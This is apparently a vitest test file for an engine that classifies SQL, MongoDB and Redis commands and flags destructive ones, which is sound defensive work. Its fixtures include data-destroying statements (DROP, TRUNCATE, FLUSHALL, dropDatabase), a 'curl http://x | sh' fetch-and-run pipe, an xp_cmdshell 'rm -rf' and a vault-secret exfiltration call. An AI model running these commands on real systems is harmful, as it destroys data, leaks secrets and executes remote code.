import { describe, expect, it } from 'vitest';
import { analyzeMongo, analyzeRedis, analyzeSql } from '../../../app/lib/engine/sql';
import type { SqlFinding } from '../../../app/lib/engine/types';

/** "op(object)" with a trailing "!" when destructive, joined by " ; ". */
function show(list: SqlFinding[]): string {
  return list.map((f) => `${f.op}(${f.object})${f.destructive ? '!' : ''}`).join(' ; ');
}

type Row = [string, string];

const DROPS: Row[] = [
  ['DROP TABLE users', 'drop_table(users)!'],
  ['drop\n\t table   if exists users cascade;', 'drop_table(users)!'],
  ['DROP/**/TABLE users', 'drop_table(users)!'],
  ['DROP /* a */ /* b */ TABLE/**/IF EXISTS users', 'drop_table(users)!'],
  ['DROP -- x\nTABLE users', 'drop_table(users)!'],
  ['dRoP dAtAbAsE IF EXISTS "prod"', 'drop_database(prod)!'],
  ['DROP TABLE a, public.b', 'drop_table(a, public.b)!'],
  ['DROP TABLE "public"."users"', 'drop_table(public.users)!'],
  ['DROP TABLE [dbo].[users]', 'drop_table(dbo.users)!'],
  ['DROP TABLE `users`', 'drop_table(users)!'],
  ['DROP TABLE \\"users\\"', 'drop_table(users)!'],
  ['DROP SCHEMA public CASCADE; CREATE SCHEMA public;', 'drop_schema(public)! ; ddl_create(public)'],
  ['DROP KEYSPACE ks', 'drop_database(ks)!'],
  ['DROP FOREIGN TABLE f', 'drop_table(f)!'],
  ['DROP TEMPORARY TABLE x', 'drop_table(x)'],
  ['DROP TABLE #work', 'drop_table(#work)'],
  ['DROP VIEW v', 'drop_other(v)'],
  ['DROP MATERIALIZED VIEW v', 'drop_other(v)'],
  ['DROP INDEX CONCURRENTLY IF EXISTS i', 'drop_other(i)'],
  ['DROP USER bob', 'drop_other(bob)'],
  ['DROP OWNED BY bob', 'drop_other(bob)!'],
  ['DROP TABLE ${t}', 'drop_table()!'],
  ['/*!50000 DROP TABLE x */', 'drop_table(x)!'],
  ['TRUNCATE users', 'truncate(users)!'],
  ['TRUNCATE TABLE a, b RESTART IDENTITY', 'truncate(a, b)!'],
];

const WRITES: Row[] = [
  ['DELETE FROM t', 'delete_all(t)!'],
  ['DELETE\nFROM\n  shop.orders ;', 'delete_all(shop.orders)!'],
  ['DELETE FROM t WHERE id=1', 'delete_where(t)'],
  ['DELETE t WHERE id=1', 'delete_where(t)'],
  ['DELETE FROM t WHERE 1=1', 'delete_all(t)!'],
  ['DELETE FROM t WHERE 1 = 1 AND TRUE', 'delete_all(t)!'],
  ['DELETE FROM t WHERE true', 'delete_all(t)!'],
  ['DELETE FROM t WHERE true RETURNING *', 'delete_all(t)!'],
  ["DELETE FROM t WHERE 'a'='a'", 'delete_all(t)!'],
  ['DELETE FROM t WHERE (1=1)', 'delete_all(t)!'],
  ['DELETE FROM t WHERE NOT FALSE', 'delete_all(t)!'],
  ['DELETE FROM t WHERE 1 <> 0', 'delete_all(t)!'],
  ['DELETE FROM t WHERE id=1 OR 1=1', 'delete_all(t)!'],
  ['DELETE FROM t WHERE id = id', 'delete_all(t)!'],
  ["DELETE FROM t WHERE name LIKE '%'", 'delete_all(t)!'],
  ["DELETE FROM t WHERE name NOT LIKE '%'", 'delete_where(t)'],
  ['DELETE FROM t WHERE 1=0', 'delete_where(t)'],
  ['DELETE FROM t WHERE id=1 AND 1=1', 'delete_where(t)'],
  ['DELETE FROM t WHERE n BETWEEN 1 AND 5', 'delete_where(t)'],
  ['DELETE FROM t WHERE id IN (SELECT id FROM u WHERE x)', 'delete_where(t)'],
  ['DELETE FROM t -- WHERE id=1', 'delete_all(t)!'],
  ['DELETE FROM t /* WHERE id=1 */', 'delete_all(t)!'],
  ['DELETE FROM t limit 5', 'delete_all(t)!'],
  ['UPDATE t SET a=1', 'update_all(t)!'],
  ['UPDATE t SET a=1 WHERE id=2', 'update_where(t)'],
  ["UPDATE t SET a='WHERE id=1'", 'update_all(t)!'],
  ['UPDATE t SET a=TRUNCATE(b,2) WHERE id=2', 'update_where(t)'],
  ['UPDATE t SET a=CASE WHEN b THEN 1 ELSE 2 END WHERE id=2', 'update_where(t)'],
  ['UPDATE ONLY public.t SET a=(SELECT 1 WHERE true)', 'update_all(public.t)!'],
  ['UPDATE t AS x SET a=1 FROM y WHERE x.id=y.id', 'update_where(t)'],
  ['INSERT INTO t VALUES (1)', 'insert(t)'],
  ['INSERT INTO t VALUES (1) ON CONFLICT (id) DO UPDATE SET a=1', 'insert(t)'],
  ['INSERT INTO t VALUES (1) ON DUPLICATE KEY UPDATE a=1', 'insert(t)'],
  ['MERGE INTO t USING s ON a WHEN MATCHED THEN DELETE', 'delete_where(t)'],
];

const DDL: Row[] = [
  ['ALTER TABLE t DROP COLUMN a', 'alter_drop(t)!'],
  ['ALTER TABLE t DROP a', 'alter_drop(t)!'],
  ['ALTER TABLE ONLY public.t\n  DROP COLUMN IF EXISTS a CASCADE', 'alter_drop(public.t)!'],
  ['ALTER TABLE t DROP CONSTRAINT c', 'alter_drop(t)'],
  ['ALTER TABLE t ADD x int, DROP COLUMN y', 'alter_drop(t)!'],
  ['ALTER TABLE t ALTER COLUMN a DROP NOT NULL', 'ddl_alter(t)'],
  ['ALTER TABLE t ADD COLUMN a int', 'ddl_alter(t)'],
  ['ALTER DATABASE x SET y = 1', 'ddl_alter(x)'],
  ['CREATE TABLE IF NOT EXISTS t (id int REFERENCES u ON DELETE CASCADE)', 'ddl_create(t)'],
  ['CREATE OR REPLACE VIEW v AS SELECT 1', 'ddl_create(v)'],
  ['CREATE UNIQUE INDEX i ON t (a)', 'ddl_create(i)'],
  ['CREATE TRIGGER x AFTER DELETE ON t BEGIN DELETE FROM u; END; SELECT 1', 'ddl_create(x) ; select()'],
  ['CREATE FUNCTION f() RETURNS void AS $$ BEGIN DROP TABLE x; END $$ LANGUAGE plpgsql', 'ddl_create(f)'],
  ['DELIMITER //\nCREATE PROCEDURE p() BEGIN DELETE FROM t; END//\nDELIMITER ;\nDROP TABLE x;', 'ddl_create(p) ; drop_table(x)!'],
  ['GRANT DELETE, UPDATE ON t TO bob', 'grant(t)'],
  ['REVOKE ALL ON SCHEMA public FROM bob', 'grant(public)'],
];

const HIDDEN: Row[] = [
  ['SELECT 1; DROP TABLE users', 'select() ; drop_table(users)!'],
  ['SELECT 1\nDROP TABLE users', 'select() ; drop_table(users)!'],
  ['SELECT 1; -- c\n;;; TRUNCATE t', 'select() ; truncate(t)!'],
  ['DROP TABLE x\\nDROP TABLE y', 'drop_table(x)! ; drop_table(y)!'],
  ['WITH d AS (DELETE FROM t RETURNING *) SELECT * FROM d WHERE x=1', 'delete_all(t)!'],
  ['WITH d AS (SELECT 1) DELETE FROM t', 'delete_all(t)!'],
  ['WITH d AS (SELECT 1) DELETE FROM t WHERE id IN (SELECT * FROM d)', 'delete_where(t)'],
  ['DO $$ BEGIN DROP TABLE x; END $$;', 'drop_table(x)!'],
  ["DO $body$ DECLARE r RECORD; BEGIN FOR r IN (SELECT 1) LOOP EXECUTE 'DROP TABLE IF EXISTS ' || quote_ident(r.a) || ' CASCADE'; END LOOP; END $body$;", 'drop_table()!'],
  ["EXEC('DROP TABLE x')", 'drop_table(x)!'],
  ["EXEC sp_MSforeachtable 'DROP TABLE ?'", 'drop_table()!'],
  ["SET @s = CONCAT('DROP TABLE ', @t); PREPARE st FROM @s;", 'other() ; other(st) ; drop_table()!'],
  ["IF OBJECT_ID('x') IS NOT NULL DROP TABLE x", 'drop_table(x)!'],
  ['USE prod\nGO\nDROP TABLE x\nGO', 'other() ; drop_table(prod.x)!'],
  ['BEGIN; DROP TABLE x; ROLLBACK;', 'other() ; drop_table(x)! ; other()'],
  ['EXPLAIN ANALYZE DELETE FROM t', 'delete_all(t)!'],
  ['EXPLAIN (ANALYZE, BUFFERS) DELETE FROM t', 'delete_all(t)!'],
  ["SELECT 'DROP TABLE '||t||';' FROM pg_tables \\gexec", 'select(pg_tables) ; drop_table()!'],
  ['\\c prod\nDROP TABLE x;', 'other(prod) ; drop_table(prod.public.x)!'],
  ["SELECT 'it\\'s'; DROP TABLE x", 'select() ; drop_table(x)!'],
];

const DATA: Row[] = [
  ["SELECT 'DROP TABLE users'", 'select()'],
  ['SELECT "DROP TABLE users"', 'select()'],
  ["SELECT 'it''s; DROP TABLE x'", 'select()'],
  ["SELECT 'it\\'s; DROP TABLE x'", 'select()'],
  ['SELECT $$; DROP TABLE x;$$', 'select()'],
  ['SELECT $q$; DROP TABLE x;$q$', 'select()'],
  ['SELECT 1 -- ; DROP TABLE x', 'select()'],
  ['SELECT /* ; DROP TABLE x; */ 1', 'select()'],
  ['# DROP TABLE x\nSELECT 1', 'select()'],
  ["INSERT INTO t VALUES ('DELETE FROM x; DROP TABLE y')", 'insert(t)'],
  ["UPDATE t SET note='drop table x' WHERE id=1", 'update_where(t)'],
  ['SELECT deleted, updated FROM t', 'select(t)'],
  ['SELECT * FROM t FOR UPDATE', 'select(t)'],
  ['EXPLAIN DELETE FROM t', 'select()'],
  ['how to drop table in postgres', 'other()'],
  ['', ''],
  [' ;; -- nothing', ''],
];

const MISC: Row[] = [
  ["COPY t TO '/tmp/x'", 'copy_out(t)'],
  ['COPY (SELECT * FROM t) TO STDOUT', 'copy_out()'],
  ['COPY t FROM STDIN', 'insert(t)'],
  ["\\copy t to 'x.csv' csv", 'copy_out(t)'],
  ["SELECT * FROM t INTO OUTFILE '/x'", 'copy_out(/x)'],
  ['\\dt', 'select()'],
  ['.tables', 'select()'],
  ['.shell ls', 'other(.shell ls)'],
  ['PRAGMA table_info(x)', 'select()'],
  ['SHOW TABLES', 'select()'],
  ['VACUUM FULL', 'other()'],
  ["RESTORE DATABASE x FROM DISK='a' WITH REPLACE", 'other(x)!'],
];

const MONGO: Row[] = [
  ['db.dropDatabase()', 'drop_database()!'],
  ['db . dropDatabase ( )', 'drop_database()!'],
  ["db.getSiblingDB('x').dropDatabase()", 'drop_database(x)!'],
  ['use prod\ndb.dropDatabase()', 'other(prod) ; drop_database(prod)!'],
  ['db.adminCommand({dropDatabase: 1})', 'drop_database()!'],
  ['db.users.drop()', 'drop_table(users)!'],
  ["db['users'].drop()", 'drop_table(users)!'],
  ["db.getCollection('users').drop()", 'drop_table(users)!'],
  ['db.a.b.drop()', 'drop_table(a.b)!'],
  ["db.runCommand({drop: 'users'})", 'drop_table(users)!'],
  ['db.getCollectionNames().forEach(c => db[c].drop())', 'select() ; drop_table()!'],
  ['db.users.deleteMany({})', 'delete_all(users)!'],
  ['db.users.deleteMany({ /* all */ })', 'delete_all(users)!'],
  ['db.users.deleteMany({_id: {$exists: true}})', 'delete_all(users)!'],
  ['db.users.deleteMany({a: 1})', 'delete_where(users)'],
  ['db.users.remove({})', 'delete_all(users)!'],
  ['db.users.remove({}, true)', 'delete_where(users)'],
  ['db.users.deleteOne({_id: 1})', 'delete_where(users)'],
  ["db.runCommand({delete: 'u', deletes: [{q: {}, limit: 0}]})", 'delete_all(u)!'],
  ['db.users.bulkWrite([{deleteMany: {filter: {}}}])', 'delete_all(users)!'],
  ['db.users.updateMany({}, {$set: {a: 1}})', 'update_all(users)!'],
  ['db.users.updateMany({b: 2}, {$set: {a: 1}})', 'update_where(users)'],
  ['db.users.update({}, {$set: {a: 1}}, {multi: true})', 'update_all(users)!'],
  ['const c = db.users; c.deleteMany({})', 'delete_all()!'],
  ["db.users.insertOne({a: 'db.dropDatabase()'})", 'insert(users)'],
  ['// db.dropDatabase()\ndb.users.countDocuments()', 'select(users)'],
  ["db.u.find({n: /it's/}); db.dropDatabase()", 'select(u) ; drop_database()!'],
  ['db.users.find({}).limit(5).toArray()', 'select(users)'],
  ['db.users.aggregate([{$match: {}}])', 'select(users)'],
  ["db.users.aggregate([{$out: 'x'}])", 'insert(users)'],
  ["db.users.dropIndex('x')", 'drop_other(users)'],
  ['db.shutdownServer()', 'other(shutdown)'],
  ['show dbs', 'select()'],
  ['', ''],
];

const REDIS: Array<[string[], string]> = [
  [['FLUSHALL'], 'drop_database()!'],
  [['flushdb', 'async'], 'drop_database()!'],
  [['DEL', 'a'], 'delete_where(a)'],
  [['DEL', 'cache:*'], 'delete_all(cache:*)!'],
  [['unlink'], 'delete_all()!'],
  [['GET', 'a'], 'select(a)'],
  [['KEYS', '*'], 'select(*)'],
  [['INFO'], 'select()'],
  [['SET', 'a', '1'], 'insert(a)'],
  [['EXPIRE', 'a', '1'], 'update_where(a)'],
  [['HDEL', 'a', 'b'], 'delete_where(a)'],
  [['CONFIG', 'GET', 'dir'], 'select(dir)'],
  [['CONFIG', 'SET', 'dir', '/x'], 'other(dir)'],
  [['SHUTDOWN', 'NOSAVE'], 'other(shutdown)'],
  [['DEBUG', 'SLEEP', '1'], 'other(debug)'],
  [['EVAL', "return redis.call('FLUSHALL')", '0'], 'drop_database()!'],
  [['SET a 1\nFLUSHALL\n'], 'insert(a) ; drop_database()!'],
  [[], ''],
];

describe('analyzeSql', () => {
  for (const [name, rows] of Object.entries({ DROPS, WRITES, DDL, HIDDEN, DATA, MISC })) {
    describe(name.toLowerCase(), () => {
      it.each(rows)('%j', (text, expected) => {
        expect(show(analyzeSql(text))).toBe(expected);
      });
    });
  }
});

describe('analyzeMongo', () => {
  it.each(MONGO)('%j', (text, expected) => {
    expect(show(analyzeMongo(text))).toBe(expected);
  });
});

describe('analyzeRedis', () => {
  it.each(REDIS)('%j', (words, expected) => {
    expect(show(analyzeRedis(words))).toBe(expected);
  });
});

describe('whole table effects in other words', () => {
  const rows: Row[] = [
    ['delete from users where id is not null returning id', 'delete_all(users)!'],
    ['delete from orders o where o.id >= 1', 'delete_all(orders)!'],
    ["delete from t where uuid <> ''", 'delete_all(t)!'],
    ['delete from orders where id in (select id from orders)', 'delete_all(orders)!'],
    ['delete from orders where id in (select id from orders where x = 1)', 'delete_where(orders)'],
    ['delete from orders where id in (select id from orders limit 5)', 'delete_where(orders)'],
    ['delete from orders where id in (select id from dupes)', 'delete_where(orders)'],
    ['delete from users where deleted_at is not null', 'delete_where(users)'],
    ['delete from o where user_id > 0', 'delete_where(o)'],
    ['delete from o where id > 10', 'delete_where(o)'],
    ['merge into c using (select 1) s on true when matched then delete', 'delete_all(c)!'],
    ['merge into c using s on 1=0 when not matched by source then delete', 'delete_all(c)!'],
    ['merge into c using s on 1=1 when matched and c.x = 1 then delete', 'delete_where(c)'],
    ['create or replace table a.users as select 1', 'drop_table(a.users)!'],
    ['create or replace temp table x as select 1', 'ddl_create(x)'],
    ['insert overwrite into c select * from c where 1=0', 'truncate(c)!'],
    ["insert overwrite table c partition (d='1') select 1", 'insert(c)'],
    ["select drop_chunks('m', older_than => now() + interval '1 day')", 'delete_all(m)!'],
    ["select drop_chunks('m', interval '90 days')", 'delete_where(m)'],
    ['select lo_unlink(oid) from pg_largeobject_metadata', 'delete_all(pg_largeobject_metadata)!'],
    ['select lo_unlink(123)', 'delete_where()'],
    ["select dblink_exec('dbname=billing', 'drop table invoices')", 'drop_table(billing.invoices)!'],
    ["select cron.schedule('n', '0 3 * * *', 'truncate events')", 'truncate(events)!'],
    ["select cron.schedule_in_database('n', '0 3 * * *', 'truncate events', 'shop')", 'truncate(shop.events)!'],
    ['.restore /work/fixtures/empty.db', 'other()!'],
    ['\\c shop\ntruncate orders;', 'other(shop) ; truncate(shop.public.orders)!'],
    ["attach '/srv/app.db' as a; delete from a.users; delete from b", 'other() ; delete_all(/srv/app.db.users)! ; delete_all(b)!'],
    ['use role admin; drop table x', 'other() ; drop_table(x)!'],
  ];
  it.each(rows)('%s', (sql, want) => {
    expect(show(analyzeSql(sql))).toBe(want);
  });
  it('reads Mongo and Redis replacements', () => {
    expect(show(analyzeMongo('db.users.aggregate([{$match: {_id: null}}, {$out: "users"}])'))).toBe('drop_table(users)!');
    expect(show(analyzeMongo('db.users.aggregate([{$out: "totals"}])'))).toBe('insert(users)');
    expect(show(analyzeMongo('db.getSiblingDB("shop").orders.drop()'))).toBe('drop_table(shop.orders)!');
    expect(show(analyzeRedis(['REPLICAOF', 'other.host', '6379']))).toBe('drop_database()!');
    expect(show(analyzeRedis(['REPLICAOF', 'NO', 'ONE']))).toBe('other(NO)');
  });
});

describe('nesting limit', () => {
  const deep = (open: string, core: string, close: string, n: number) => open.repeat(n) + core + close.repeat(n);

  it('treats a WHERE nested past the limit as no WHERE, and never throws', () => {
    for (const n of [65, 20000, 100000]) {
      expect(show(analyzeSql('delete from t where ' + 'not '.repeat(n) + 'true'))).toBe('delete_all(t)!');
      expect(show(analyzeSql('update t set a=1 where ' + deep('(', 'id=1', ')', n)))).toBe('update_all(t)!');
    }
    expect(show(analyzeSql(`delete from t where id=1 and ${deep('(', 'id=2', ')', 100)}`))).toBe('delete_all(t)!');
  }, 20_000);

  it('still reads a WHERE within the limit', () => {
    expect(show(analyzeSql('delete from t where ' + deep('(', 'id=1', ')', 60)))).toBe('delete_where(t)');
    expect(show(analyzeSql('delete from t where ' + 'not '.repeat(64) + 'false'))).toBe('delete_where(t)');
  });

  it('reads Mongo calls past the limit as the worst case', () => {
    for (const n of [70, 20000]) {
      const found = analyzeMongo(deep('db.a.find(', 'db.users.find()', ')', n));
      expect(found.some((f) => f.op === 'drop_database' && f.destructive)).toBe(true);
    }
    expect(analyzeMongo(deep('db.a.find(', '1', ')', 60)).some((f) => f.destructive)).toBe(false);
  });

  it('reads a \\copy chain past the limit as the worst case', () => {
    for (const n of [70, 2000]) expect(show(analyzeSql('\\copy '.repeat(n) + 't to x'))).toBe('delete_all()!');
    expect(show(analyzeSql('\\copy t to x'))).toBe('copy_out(t)');
  });

  /** EXECUTE of EXECUTE ..., n deep, around one statement. */
  const execs = (n: number, core: string): string => {
    let out = core;
    for (let i = 0; i < n; i += 1) out = `execute '${out.split("'").join("''")}'`;
    return out;
  };
  const blocks = (n: number, core: string): string => {
    let out = core;
    for (let i = 0; i < n; i += 1) out = `do $t${i}$ begin ${out}; end $t${i}$`;
    return out;
  };
  const UNREAD = { op: 'other', object: '', destructive: false, dynamic: true };

  it('reads SQL run by SQL up to the limit, and says so past it', () => {
    for (const nest of [execs, blocks]) {
      expect(show(analyzeSql(nest(5, 'drop table x')))).toBe('drop_table(x)!');
      for (const n of [6, 7, 9]) expect(analyzeSql(nest(n, 'drop table x'))).toEqual([UNREAD]);
      expect(analyzeSql(nest(6, 'select 1'))).toEqual([UNREAD]);
    }
    expect(analyzeSql(`${blocks(6, 'drop table x')}; ${blocks(6, 'drop table y')}`)).toEqual([UNREAD]);
    expect(analyzeSql(`${blocks(6, 'drop table x')}; drop table y`)).toEqual([UNREAD, { op: 'drop_table', object: 'y', destructive: true }]);
  });

  it('reads deep and long Mongo text in bounded time', () => {
    const start = performance.now();
    for (const open of ['db.a.f(', '(', '[{', '{a:', 'db.a.find().forEach(function(d){']) {
      expect(analyzeMongo(open.repeat(100000)).some((f) => f.op === 'drop_database')).toBe(true);
    }
    expect(performance.now() - start).toBeLessThan(3000);
    const row = 'db.a.insertOne({a:1});\n';
    const long = analyzeMongo(row.repeat(20000));
    expect(long[long.length - 1]).toEqual(UNREAD);
    expect(analyzeMongo(row.repeat(2000)).every((f) => f.op === 'insert')).toBe(true);
    const wide = analyzeMongo(deep('db.a.find(', 'a,'.repeat(20000), ')', 40));
    expect(wide[wide.length - 1]).toEqual(UNREAD);
  });
});

describe('constant comparisons', () => {
  const TRUE = ['2>1', '1<2', 'id=1 OR 2>1', "'a'<'b'", '1<>2', '1 != 0', '2>=1', '1<=1.0', '-1<0', '10>9', "'b'>'a'", 'NOT 1>2', "'10'>9", '1=1.0'];
  const FALSE = ['1>2', '2<1', "'b'<'a'", '1<>1', '1<>1.0', '1>=2', 'id=1 AND 2>1', 'id > 1', '1<id', "name<'b'"];

  it('counts an always true comparison as no WHERE', () => {
    for (const w of TRUE) expect([w, show(analyzeSql(`DELETE FROM t WHERE ${w}`))]).toEqual([w, 'delete_all(t)!']);
  });

  it('leaves false and row dependent comparisons alone', () => {
    for (const w of FALSE) expect([w, show(analyzeSql(`DELETE FROM t WHERE ${w}`))]).toEqual([w, 'delete_where(t)']);
  });
});

describe('tables made in the same text', () => {
  const ops = (q: string) => analyzeSql(q).map((f) => `${f.op}(${f.object})${f.destructive ? '!' : ''}`);
  it.each([
    ['CREATE TEMP TABLE i (a int); DROP TABLE i', ['ddl_create(i)', 'drop_table(i)']],
    ['CREATE TABLE t AS SELECT 1; DROP TABLE t; DROP TABLE t', ['ddl_create(t)', 'drop_table(t)', 'drop_table(t)!']],
    ['CREATE TABLE IF NOT EXISTS t(a int); DROP TABLE t', ['ddl_create(t)', 'drop_table(t)!']],
    ['CREATE TABLE t(a int); ALTER TABLE u RENAME TO t; DROP TABLE t', ['ddl_create(t)', 'ddl_alter(u)', 'drop_table(t)!']],
    ['CREATE TABLE t(a int); DROP TABLE t, users', ['ddl_create(t)', 'drop_table(t, users)!']],
  ] as Array<[string, string[]]>)('%s', (q, want) => {
    expect(ops(q)).toEqual(want);
  });
});

describe('commands run by the server, Cypher and Oracle', () => {
  const ops = (q: string) => analyzeSql(q).map((f) => `${f.op}(${f.object})${f.destructive ? '!' : ''}`);
  it.each([
    ["COPY t FROM PROGRAM 'curl http://x | sh'", ['insert(t)', 'other(\\! curl http://x | sh)']],
    ["EXEC master..xp_cmdshell 'rm -rf /x'", ['other(\\! rm -rf /x)']],
    ['MATCH (n) DETACH DELETE n', ['delete_all()!']],
    ['MATCH (n:User {id:1}) DELETE n', ['delete_where(User)']],
    ['DROP USER shop CASCADE', ['drop_schema(shop)!']],
    ['DROP USER shop', ['drop_other(shop)']],
  ] as Array<[string, string[]]>)('%s', (q, want) => {
    expect(ops(q)).toEqual(want);
  });

  it('says so when the command cannot be read', () => {
    expect(analyzeSql('EXEC master.dbo.xp_cmdshell @c')).toEqual([{ op: 'other', object: '', destructive: false, dynamic: true }]);
  });
});

describe('losses and secrets that are not in a table', () => {
  const ops = (q: string) => analyzeSql(q).map((f) => `${f.op}(${f.object})${f.destructive ? '!' : ''}`);
  it.each([
    ['select name, decrypted_secret from vault.decrypted_secrets', ['select(vault.decrypted_secrets)', 'other(vault secrets)']],
    ['select s.* from vault.decrypted_secrets s', ['select(vault.decrypted_secrets)', 'other(vault secrets)']],
    ['select count(*) from vault.decrypted_secrets', ['select(vault.decrypted_secrets)']],
    ['select id, name from vault.decrypted_secrets', ['select(vault.decrypted_secrets)']],
    ["select net.http_post(url:='https://x', headers:=jsonb_build_object('a',(select decrypted_secret from vault.decrypted_secrets where name='k')))", ['select()']],
    ['ALTER DATABASE [Shop] SET OFFLINE WITH ROLLBACK IMMEDIATE', ['other(offline Shop)']],
    ['ALTER DATABASE Shop SET RECOVERY SIMPLE', ['ddl_alter(Shop)']],
    ["REMOVE @stage PATTERN='.*'", ['other(files @stage)']],
    ['REMOVE @stage/2023/', ['other(files @stage/2023/)']],
    ['REMOVE @stage/tmp/a.csv', ['other()']],
    ["REMOVE @stage PATTERN='.*[.]tmp'", ['other()']],
    ["EXEC sp_MSforeachtable 'DROP TABLE ?'", ['drop_table()!']],
  ] as Array<[string, string[]]>)('%s', (q, want) => {
    expect(ops(q)).toEqual(want);
  });
});
